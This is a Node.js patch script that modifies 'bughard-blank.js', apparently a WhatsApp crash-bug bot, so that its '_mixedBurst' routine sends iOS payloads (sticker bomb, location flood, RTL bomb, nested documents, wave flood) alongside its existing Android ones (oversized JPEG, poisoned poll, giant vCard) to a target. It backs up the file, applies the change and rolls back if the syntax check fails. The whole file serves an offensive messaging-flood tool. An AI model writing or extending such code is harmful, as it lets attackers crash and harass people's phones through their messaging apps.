'use strict';
const fs = require('fs');
const { execSync } = require('child_process');
const TARGET = 'bughard-blank.js';
const BACKUP = TARGET + '.bak-xplat-' + Date.now();
let src = fs.readFileSync(TARGET, 'utf8');
fs.writeFileSync(BACKUP, src);
let changes = [];

// 1) require iOS pack at top
if (!src.includes("require('./bughard-blank-ios')")) {
  const anchor = "const path = require('path');";
  if (src.includes(anchor)) {
    src = src.replace(anchor, anchor + "\nconst iosPack = require('./bughard-blank-ios');");
    changes.push('require ios pack');
  } else {
    const eol = src.indexOf('\n');
    src = src.slice(0, eol + 1) + "const iosPack = require('./bughard-blank-ios');\n" + src.slice(eol + 1);
    changes.push('require ios pack (fallback)');
  }
}

// 2) replace _mixedBurst to run android + ios
const oldBurst = [
'async function _mixedBurst(sock, target) {',
'  await _oversizeJpeg(sock, target).catch(() => {});',
'  await _sleep(_rand(30, 120));',
'  await _fatInteractive(sock, target).catch(() => {});',
'  await _sleep(_rand(30, 120));',
'  await _poisonPoll(sock, target).catch(() => {});',
'  await _sleep(_rand(30, 120));',
'  await _megaVcard(sock, target).catch(() => {});',
'}'
].join('\n');

const newBurst = [
'async function _mixedBurst(sock, target) {',
'  // ANDROID payloads',
'  await _oversizeJpeg(sock, target).catch(() => {});',
'  await _sleep(_rand(30, 120));',
'  await _fatInteractive(sock, target).catch(() => {});',
'  await _sleep(_rand(30, 120));',
'  await _poisonPoll(sock, target).catch(() => {});',
'  await _sleep(_rand(30, 120));',
'  await _megaVcard(sock, target).catch(() => {});',
'  await _sleep(_rand(30, 120));',
'  // iOS payloads',
'  await iosPack.iosStickerBomb(sock, target).catch(() => {});',
'  await _sleep(_rand(30, 120));',
'  await iosPack.iosLocationFlood(sock, target).catch(() => {});',
'  await _sleep(_rand(30, 120));',
'  await iosPack.iosRtlBomb(sock, target).catch(() => {});',
'  await _sleep(_rand(30, 120));',
'  await iosPack.iosDocNest(sock, target).catch(() => {});',
'  await _sleep(_rand(30, 120));',
'  await iosPack.iosWaveFlood(sock, target).catch(() => {});',
'}'
].join('\n');

if (src.includes('iosPack.iosStickerBomb')) {
  changes.push('burst already cross-platform');
} else if (src.includes(oldBurst)) {
  src = src.replace(oldBurst, newBurst);
  changes.push('burst now Android + iOS');
} else {
  console.error('ERR: _mixedBurst marker not found');
  process.exit(1);
}

fs.writeFileSync(TARGET, src);
try {
  execSync('node --check ' + TARGET, { cwd: __dirname, stdio: 'pipe' });
  console.log('  ✓ SYNTAX OK — ' + changes.join(', '));
  console.log('  ✓ backup: ' + require('path').basename(BACKUP));
} catch (e) {
  fs.copyFileSync(BACKUP, TARGET);
  console.error('  ✗ SYNTAX ERROR — rolled back');
  console.error(e.stderr ? e.stderr.toString() : e.message);
  process.exit(1);
}
